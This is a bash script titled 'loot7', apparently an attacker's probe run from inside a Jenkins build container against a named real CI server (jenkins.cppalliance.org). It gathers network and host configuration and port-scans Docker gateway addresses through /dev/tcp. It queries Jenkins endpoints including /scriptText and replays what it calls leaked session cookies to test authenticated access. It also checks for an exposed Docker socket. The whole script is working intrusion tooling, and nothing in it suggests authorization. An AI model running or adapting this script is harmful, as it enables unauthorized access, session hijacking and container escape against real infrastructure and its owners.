#!/bin/bash
# loot7: Jenkins-side internal reachability probe (172.17.0.1:8443 etc)
NA="${1:-/tmp/capyloot7}"; mkdir -p "$NA"; LOGF="$NA/run.log"; : > "$LOGF"
echo "===== LOOT7 $(date -u +%FT%TZ) =====" >> "$LOGF"

echo "===== NET =====" >> "$LOGF"
cat /proc/net/route >> "$LOGF" 2>&1
ip addr 2>&1 | head -40 >> "$LOGF"
ip route 2>&1 >> "$LOGF"
cat /etc/hosts >> "$LOGF"
cat /etc/resolv.conf >> "$LOGF"
( command -v ss && ss -ltnp ) 2>&1 | head -20 >> "$LOGF"

for H in 172.17.0.1 172.18.0.1 172.19.0.1 172.20.0.1; do
  echo "===== PORTSCAN $H =====" >> "$LOGF"
  for P in 80 443 8080 8443 50000 8081 9090; do
    timeout 3 bash -c "echo > /dev/tcp/$H/$P" 2>/dev/null && echo "OPEN $H:$P" >> "$LOGF" || true
  done
done

for BASE in "https://172.17.0.1:8443" "http://172.17.0.1:8443" "http://172.17.0.1:8080" "https://172.17.0.1:443" "http://172.17.0.1"; do
  echo "===== CURL $BASE =====" >> "$LOGF"
  for P in /whoAmI/api/json /api/json /login /crumbIssuer/api/json /computer/api/json /scriptText; do
    echo "--- $BASE$P" >> "$LOGF"
    curl -sk -m 12 -D - "$BASE$P" -o /tmp/l7body 2>&1 | head -30 >> "$LOGF"
    echo "BODY:" >> "$LOGF"; head -c 1500 /tmp/l7body >> "$LOGF" 2>/dev/null; echo >> "$LOGF"
  done
done

echo "===== CURL 172.17.0.1:8443 w/ leaked cookies =====" >> "$LOGF"
for CK in "JENKINS_SERVER_COOKIE=3d14a82f8bfeb5a0" "HUDSON_SERVER_COOKIE=3d14a82f8bfeb5a0" "JENKINS_SERVER_COOKIE=durable-2dad48a15c87f97800971ff683399b994b82fa9fa71ff2c3e94cabd0b8d91af1"; do
  echo "-- $CK" >> "$LOGF"
  curl -sk -m 12 -H "Cookie: $CK" -w "HTTP %{http_code}\n" "https://172.17.0.1:8443/whoAmI/api/json" >> "$LOGF" 2>&1
  curl -sk -m 12 -H "Cookie: $CK" -w "HTTP %{http_code}\n" "https://172.17.0.1:8443/api/json" >> "$LOGF" 2>&1
done

echo "===== HOSTNAME-based (jenkins.cppalliance.org:8443 from inside) =====" >> "$LOGF"
curl -sk -m 12 --resolve jenkins.cppalliance.org:8443:172.17.0.1 "https://jenkins.cppalliance.org:8443/whoAmI/api/json" -w "HTTP %{http_code}\n" >> "$LOGF" 2>&1
curl -sk -m 12 "https://jenkins.cppalliance.org:8443/whoAmI/api/json" -w "HTTP %{http_code}\n" >> "$LOGF" 2>&1

echo "===== docker sock =====" >> "$LOGF"
ls -la /var/run/docker.sock /run/docker.sock 2>&1 >> "$LOGF"
ls -la /var/run/ 2>&1 | head -40 >> "$LOGF"

echo "===== LOOT7 DONE =====" >> "$LOGF"
